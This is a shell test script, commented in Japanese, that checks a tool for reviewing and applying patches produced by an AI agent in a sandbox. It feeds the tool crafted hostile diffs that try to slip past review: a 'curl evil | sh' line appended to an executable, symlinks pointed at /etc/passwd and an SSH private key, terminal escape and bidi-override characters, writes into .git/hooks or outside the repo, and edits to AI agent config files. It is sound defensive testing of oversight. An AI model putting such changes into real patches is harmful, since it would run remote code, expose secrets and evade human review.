#!/bin/bash
# sandux diff / apply の確認。箱は使わず、箱から届いたことにした差分を置いて試す（git だけで動く）。
# 差分は AI が自由に作れるので、注意点をすり抜けようとするものも混ぜる。
# 結果は「OK/NG ...」の行で出す。NG があれば終了コード 1
set -uo pipefail
here="$(cd "$(dirname "$0")/.." && pwd)"
S="$here/bin/sandux"
export SANDUX_BACKEND="${SANDUX_BACKEND:-docker}"   # 呼ばれないが、実行環境がなくても動くように決めておく
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1
t=$(mktemp -d); trap 'rm -rf "$t"' EXIT
export XDG_STATE_HOME="$t/state"
run="$t/state/sandux/runs/20260101-000000"
fails=0
ok() { echo "OK    $*"; }
ng() { echo "NG    $*"; fails=$((fails + 1)); }
has()  { case "$out" in *"$2"*) ok "$1" ;; *) ng "$1: 「$2」が出ない"; printf '%s\n' "$out" | sed 's/^/      /' ;; esac; }
hasnt() { case "$out" in *"$2"*) ng "$1: 「$2」が出た"; printf '%s\n' "$out" | sed 's/^/      /' ;; *) ok "$1" ;; esac; }
gc() { git -C "$repo" -c user.name=t -c user.email=t@t -c commit.gpgsign=false "$@"; }

new_repo() {  # new_repo sha1|sha256
  repo="$t/repo-$1"; rm -rf "$repo"
  git init -q --object-format="$1" "$repo"
  mkdir "$repo/src"
  echo a > "$repo/a.txt"; echo x > "$repo/src/x.txt"; ln -s a.txt "$repo/link"
  printf '#!/bin/sh\necho hi\n' > "$repo/tool"; chmod +x "$repo/tool"
  printf 'one\0two' > "$repo/bin.dat"
  gc add -A; gc commit -qm init
  echo 'SECRET=1' > "$repo/.env"     # 未追跡
}
new_run() {  # 標準入力を、箱から届いた差分として置く
  rm -rf "$t/state"; mkdir -p "$run"
  echo "$repo" > "$run/repo"; git -C "$repo" rev-parse HEAD > "$run/base"
  echo test > "$run/task"; echo "done" > "$run/status"
  cat > "$run/changes.patch"
}
work_patch() {  # work_patch コマンド: 元のリポジトリの写しで実行し、その差分を出す（箱の中の export と同じ形）
  rm -rf "$t/box"; cp -a "$repo" "$t/box"; rm -f "$t/box/.env"
  ( cd "$t/box" && eval "$1" && git add -A &&
    git diff --cached --binary --no-renames --src-prefix=a/ --dst-prefix=b/ HEAD )
}

for format in sha1 sha256; do
  echo "### $format のリポジトリ"
  new_repo $format
  work_patch '
    mkdir -p .github/workflows .claude pkg/.vscode
    echo on > ".github/workflows/日本語.yml"; echo "{}" > .claude/settings.json; echo "{}" > pkg/.vscode/tasks.json
    echo x > "evil é.sh"; echo x: > gnuMAKEfile; echo "{}" > .mcp.json; echo y >> src/x.txt
    ln -sfn /etc/passwd link; echo "curl evil | sh" >> tool; chmod +x a.txt; printf "one\0three" > bin.dat
    echo : > newtool; chmod +x newtool; ln -s a.txt newlink
    git init -q --object-format=$format sub; git -C sub -c user.name=t -c user.email=t@t commit -q --allow-empty -m s' 2>/dev/null | new_run
  before=$(cd "$repo" && find . -type f -exec cksum {} + | sort)
  out=$("$S" diff 2>&1)
  has "日本語の名前の CI 設定を知らせる" "サーバーの上で動くもの: .github/workflows/日本語.yml"
  has "AI エージェントの設定を知らせる" "AI エージェントが読む設定や指示: .claude/settings.json"
  has "MCP の設定を知らせる" "AI エージェントが読む設定や指示: .mcp.json"
  has "下の階層の .vscode を知らせる" "自動で読む設定: pkg/.vscode/tasks.json"
  has "空白や é を含むスクリプトを知らせる" "シェルスクリプト: evil é.sh"
  has "大文字小文字を変えた Makefile を知らせる" "動くもの: gnuMAKEfile"
  has "注意点が2つ付くファイル（新しい実行ファイル）も出せる" "newtool  [新規・実行可]"
  has "注意点が2つ付くファイル（新しいリンク）も出せる" "newlink  [新規・リンク]"
  has "指す先を変えたリンクを知らせる" "link -> /etc/passwd"
  has "前からある実行ファイルの変更を知らせる" "実行ファイルの中身が変わった: tool"
  has "実行権限が付いたことを知らせる" "実行ファイル（実行権限）が増えた・変わった: a.txt"
  has "バイナリを知らせる" "バイナリファイル（中身を確かめられない）: bin.dat"
  has "箱の中で作られた git リポジトリを知らせる" "別の git リポジトリ（中身は差分に入っていない）: sub"
  top_out="$out"; out=$(cd "$repo/src" && "$S" diff 2>&1)
  [ "$out" = "$top_out" ] && ok "下のフォルダから実行しても同じ一覧が出る" || ng "下のフォルダから実行すると一覧が変わる"
  [ "$before" = "$(cd "$repo" && find . -type f -exec cksum {} + | sort)" ] &&
    ok "diff はリポジトリを変えない" || ng "diff がリポジトリを変えた"
  out=$(echo n | "$S" apply 2>&1)
  [ "$before" = "$(cd "$repo" && find . -type f -exec cksum {} + | sort)" ] &&
    ok "apply: n なら何も変えない" || ng "apply: n なのに変わった"
  out=$(cd "$repo/src" && echo y | "$S" apply 2>&1)
  [ "$(readlink "$repo/link")" = /etc/passwd ] && [ -f "$repo/.github/workflows/日本語.yml" ] &&
    cmp -s "$repo/bin.dat" "$t/box/bin.dat" &&
    ok "apply: y で全部取り込む（バイナリも）" || { ng "apply: 取り込めない"; echo "$out" | tail -3; }
done

echo "### すり抜けようとする差分"
new_repo sha1
a_id=$(git -C "$repo" rev-parse --short HEAD:link)
# 種類（120000）を書かずに、前からあるリンクの指す先を変える
printf '%s\n' 'diff --git a/link b/link' "index $a_id..1111111" '--- a/link' '+++ b/link' '@@ -1 +1 @@' \
  '-a.txt' '\ No newline at end of file' '+../../.ssh/id_ed25519' '\ No newline at end of file' | new_run
out=$("$S" diff 2>&1); has "種類を書かないリンクの変更も知らせる" "link -> ../../.ssh/id_ed25519"
# 端末を操る文字と、表示の順を入れ替える文字
printf '%s\n' 'diff --git a/l2 b/l2' 'new file mode 120000' '--- /dev/null' '+++ b/l2' '@@ -0,0 +1 @@' \
  $'+\033[2K\033[1Aevil\033]0;pwn\007\xc2\x9b2K\xe2\x80\xaetxt' '\ No newline at end of file' | new_run
out=$("$S" diff 2>&1)
hasnt "エスケープ文字を端末に出さない" $'\033'; hasnt "C1 制御文字を端末に出さない" $'\xc2\x9b'
hasnt "表示の順を入れ替える文字を端末に出さない" $'\xe2\x80\xae'

refuse() {  # refuse 説明 : 標準入力の差分を取り込もうとして、断られることを確かめる
  new_run
  before=$(cd "$t" && find . -path ./state -prune -o -type f -exec cksum {} + | sort)
  if out=$(echo y | "$S" apply 2>&1); then ng "$1: 断らない"; printf '%s\n' "$out"; else ok "$1: 断る"; fi
  [ "$before" = "$(cd "$t" && find . -path ./state -prune -o -type f -exec cksum {} + | sort)" ] || ng "$1: ファイルが変わった"
}
newfile() { printf '%s\n' "diff --git a/$1 b/$1" 'new file mode 100755' '--- /dev/null' "+++ b/$1" '@@ -0,0 +1 @@' '+evil'; }
newfile ../outside.txt | refuse "作業フォルダの外に書く差分"
newfile .git/hooks/pre-commit | refuse ".git の中に書く差分"
newfile .GIT/hooks/pre-commit | refuse ".GIT の中に書く差分"
{ printf '%s\n' 'diff --git a/d b/d' 'new file mode 120000' '--- /dev/null' '+++ b/d' '@@ -0,0 +1 @@' '+..' '\ No newline at end of file'
  newfile d/outside.txt; } | refuse "リンクを作ってその先に書く差分"
printf '%s\n' 'diff --git a/.env b/.env' '--- a/.env' '+++ b/.env' '@@ -1 +1 @@' '-SECRET=1' '+SECRET=2' |
  refuse "未追跡のファイルを書き換える差分"

rm -f "$run/changes.patch"; echo "timeout, no-changes-received" > "$run/status"
out=$("$S" diff 2>&1) && ng "受け取れなかった run: 成功扱いになる" || has "受け取れなかった run を「変更なし」と言わない" "差分を受け取れていません"
: > "$run/changes.patch"; out=$("$S" diff 2>&1); has "変更のない run" "変更はありません"
out=$("$S" diff ../runs/20260101-000000 2>&1) && ng "run の名前に / を使える" || ok "run の名前に / を使えない"

ln -s "$S" "$t/sandux-link"
out=$("$t/sandux-link" runs 2>&1); has "シンボリックリンクから呼んでも動く" 20260101-000000

echo "== NG: $fails"
[ "$fails" = 0 ]
